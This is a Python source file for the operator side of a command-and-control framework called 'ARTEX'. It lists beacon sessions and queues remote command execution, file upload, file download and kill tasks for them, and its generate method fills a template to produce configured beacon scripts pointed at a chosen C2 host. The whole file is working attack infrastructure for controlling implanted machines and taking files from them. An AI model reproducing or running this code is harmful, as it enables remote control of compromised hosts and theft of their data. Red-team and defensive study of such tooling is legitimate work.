import json
import os
import pathlib
import pprint
import random
import string
import tempfile
import time

from .base import Adapter, C2Error, check_single_line


class NativeAdapter(Adapter):
    """ARTEX native beacon C2 adapter.

    It reads/writes the server's native state directory: sessions are created
    by real beacons hitting the public enroll/checkin/result endpoints, and
    tasks are plain JSON files picked up by the Go server on checkin.
    """

    def _state_dir(self):
        sd = self.cfg.get("state_dir") or os.environ.get("ARTEX_C2_NATIVE_DIR")
        if not sd:
            cfgp = os.environ.get("ARTEX_C2_CONFIG") or "c2/c2-config.json"
            sd = os.path.join(os.path.dirname(os.path.abspath(cfgp)), "native")
        return sd

    def _dirs(self):
        root = self._state_dir()
        return root, os.path.join(root, "tasks"), os.path.join(root, "results")

    def _state(self):
        root, _, _ = self._dirs()
        path = os.path.join(root, "state.json")
        try:
            with open(path, encoding="utf-8") as fh:
                data = json.load(fh)
        except FileNotFoundError:
            return {"profiles": {}, "sessions": {}, "tasks": {}}
        except Exception as exc:
            raise C2Error("native C2 state unreadable: %s" % exc)
        if not isinstance(data, dict):
            return {"profiles": {}, "sessions": {}, "tasks": {}}
        data.setdefault("profiles", {})
        data.setdefault("sessions", {})
        data.setdefault("tasks", {})
        return data

    def _task_id(self):
        suffix = "".join(random.choice("abcdef0123456789") for _ in range(8))
        return "t_%d_%s" % (time.time_ns(), suffix)

    def _queue(self, session_id, kind, command="", remote="", content_b64=""):
        state = self._state()
        sess = state.get("sessions", {}).get(session_id)
        if not sess:
            raise C2Error("unknown native session %r" % session_id)
        if sess.get("status", "active") != "active" and kind != "kill":
            raise C2Error("native session %r is not active" % session_id)
        _, tasks_dir, _ = self._dirs()
        os.makedirs(tasks_dir, exist_ok=True)
        task_id = self._task_id()
        wire = {
            "id": task_id,
            "session_id": session_id,
            "kind": kind,
            "command": command,
            "remote": remote,
            "content_b64": content_b64,
        }
        fd, tmp = tempfile.mkstemp(prefix=".task-", dir=tasks_dir, text=True)
        try:
            with os.fdopen(fd, "w", encoding="utf-8") as fh:
                json.dump(wire, fh)
            os.replace(tmp, os.path.join(tasks_dir, task_id + ".json"))
        finally:
            try:
                if os.path.exists(tmp):
                    os.unlink(tmp)
            except OSError:
                pass
        return task_id

    def _wait(self, task_id, timeout=None):
        _, _, results_dir = self._dirs()
        timeout = timeout or int(self.cfg.get("result_timeout_seconds", 0) or 0) or self.timeout
        deadline = time.time() + max(1, timeout)
        path = os.path.join(results_dir, task_id + ".json")
        while time.time() < deadline:
            if os.path.exists(path):
                try:
                    with open(path, encoding="utf-8") as fh:
                        res = json.load(fh)
                except Exception:
                    time.sleep(0.05)
                    continue
                if not res.get("ok"):
                    raise C2Error(res.get("error") or "native task failed")
                return res
            time.sleep(0.1)
        raise C2Error("timed out waiting for beacon result (task %s); is the beacon checking in?" % task_id)

    def status(self):
        state = self._state()
        active = sum(1 for s in state.get("sessions", {}).values() if s.get("status") == "active")
        queued = sum(1 for t in state.get("tasks", {}).values() if t.get("status") == "queued")
        return {
            "ready": True,
            "profiles": len(state.get("profiles", {})),
            "sessions_active": active,
            "sessions_total": len(state.get("sessions", {})),
            "tasks_queued": queued,
            "tasks_total": len(state.get("tasks", {})),
        }

    def sessions(self):
        state = self._state()
        out = []
        for sid, sess in sorted(state.get("sessions", {}).items()):
            if sess.get("status", "active") != "active":
                continue
            item = dict(sess)
            item.pop("token_hash", None)
            item["id"] = sid
            item["framework"] = "native"
            out.append(item)
        return {"sessions": out, "count": len(out)}

    def listeners(self):
        state = self._state()
        out = []
        for pid, prof in sorted(state.get("profiles", {}).items()):
            out.append({
                "id": pid,
                "name": prof.get("name", ""),
                "protocol": prof.get("protocol", "http"),
                "host": prof.get("host", ""),
                "port": prof.get("port", 0),
                "sleep": prof.get("sleep", 5),
                "jitter": prof.get("jitter", 0),
                "beacon_key": str(prof.get("beacon_key", ""))[:4] + "****",
            })
        return {"profiles": out, "count": len(out)}

    def execute(self, session, command):
        check_single_line("session", session)
        check_single_line("command", command)
        if not session or not command:
            raise C2Error("session and command are required")
        task_id = self._queue(session, "execute", command=command)
        res = self._wait(task_id)
        return {
            "task_id": task_id,
            "session": session,
            "output": res.get("output", ""),
            "exit_code": res.get("exit_code"),
            "status": "completed",
        }

    def upload(self, session, local, remote):
        for k, v in (("session", session), ("local", local), ("remote", remote)):
            check_single_line(k, v)
        if not os.path.isfile(local):
            raise C2Error("local file not found: %s" % local)
        with open(local, "rb") as fh:
            raw = fh.read(20 * 1024 * 1024 + 1)
        if len(raw) > 20 * 1024 * 1024:
            raise C2Error("upload exceeds 20 MiB")
        import base64
        task_id = self._queue(session, "upload", remote=remote, content_b64=base64.b64encode(raw).decode("ascii"))
        res = self._wait(task_id)
        return {"task_id": task_id, "session": session, "remote": remote, "output": res.get("output", ""), "status": "completed"}

    def download(self, session, remote, local):
        for k, v in (("session", session), ("remote", remote), ("local", local)):
            check_single_line(k, v)
        task_id = self._queue(session, "download", remote=remote)
        res = self._wait(task_id)
        import base64
        raw = base64.b64decode(res.get("content_b64", ""))
        parent = os.path.dirname(os.path.abspath(local))
        if parent:
            os.makedirs(parent, exist_ok=True)
        with open(local, "wb") as fh:
            fh.write(raw)
        return {"task_id": task_id, "session": session, "remote": remote, "path": local, "bytes": len(raw), "status": "completed"}

    def kill(self, session):
        check_single_line("session", session)
        if not session:
            raise C2Error("session is required")
        task_id = self._queue(session, "kill")
        res = self._wait(task_id, timeout=min(self.timeout, 20))
        return {"task_id": task_id, "session": session, "output": res.get("output", ""), "status": "killed"}

    def _pick_profile(self, state, profile_id=""):
        profiles = state.get("profiles", {})
        if not profiles:
            raise C2Error("no native beacon profile configured; create one in C2 Hub first")
        want = profile_id or self.cfg.get("profile_id") or self.cfg.get("profile") or ""
        if want and want in profiles:
            return want, profiles[want]
        if want:
            for pid, prof in profiles.items():
                if prof.get("name") == want:
                    return pid, prof
        for pid, prof in profiles.items():
            if prof.get("name") == "default":
                return pid, prof
        pid = sorted(profiles.keys())[0]
        return pid, profiles[pid]

    def generate(self, protocol="https", host="", port=443, os_name="linux", arch="amd64",
                 save="", fmt="", profile_id="", artifact_id=""):
        for k, v in (("protocol", protocol), ("host", host), ("os", os_name), ("arch", arch), ("save", save)):
            check_single_line(k, v)
        if artifact_id:
            raise C2Error("native generate builds the embedded beacon; upload custom binaries in Custom Arsenal")
        state = self._state()
        pid, profile = self._pick_profile(state, profile_id)
        resolved_host = (host or profile.get("host") or "").strip()
        if not resolved_host:
            raise C2Error("host is required")
        try:
            resolved_port = int(port or profile.get("port") or 0)
        except Exception:
            raise C2Error("port must be an integer")
        if resolved_port <= 0:
            resolved_port = 443 if str(protocol).lower() == "https" else 80
        base_url = "%s://%s:%d" % (str(protocol or "http").lower(), resolved_host, resolved_port)
        config = {
            "base_url": base_url,
            "beacon_key": profile.get("beacon_key", ""),
            "profile_id": pid,
            "sleep": int(profile.get("sleep") or 5),
            "jitter": int(profile.get("jitter") or 0),
            "verify_tls": bool(self.cfg.get("verify_tls", True)),
            "user_agent": self.cfg.get("user_agent", "artex-beacon/1.0"),
        }
        template_path = pathlib.Path(__file__).with_name("native_beacon_template.py")
        try:
            template = template_path.read_text(encoding="utf-8")
        except Exception as exc:
            raise C2Error("native beacon template unavailable: %s" % exc)
        content = template.replace("__BEACON_CONFIG__", pprint.pformat(config, indent=4, sort_dicts=False, width=100))
        result = {
            "filename": "artex_beacon.py",
            "content": content,
            "profile_id": pid,
            "protocol": str(protocol or "http").lower(),
            "host": resolved_host,
            "port": resolved_port,
            "sleep": config["sleep"],
            "jitter": config["jitter"],
            "os": os_name,
            "arch": arch,
        }
        if save:
            parent = os.path.dirname(os.path.abspath(save))
            if parent:
                os.makedirs(parent, exist_ok=True)
            with open(save, "w", encoding="utf-8") as fh:
                fh.write(content)
            try:
                os.chmod(save, 0o755)
            except OSError:
                pass
            result["path"] = save
            result["saved_to"] = save
        return result
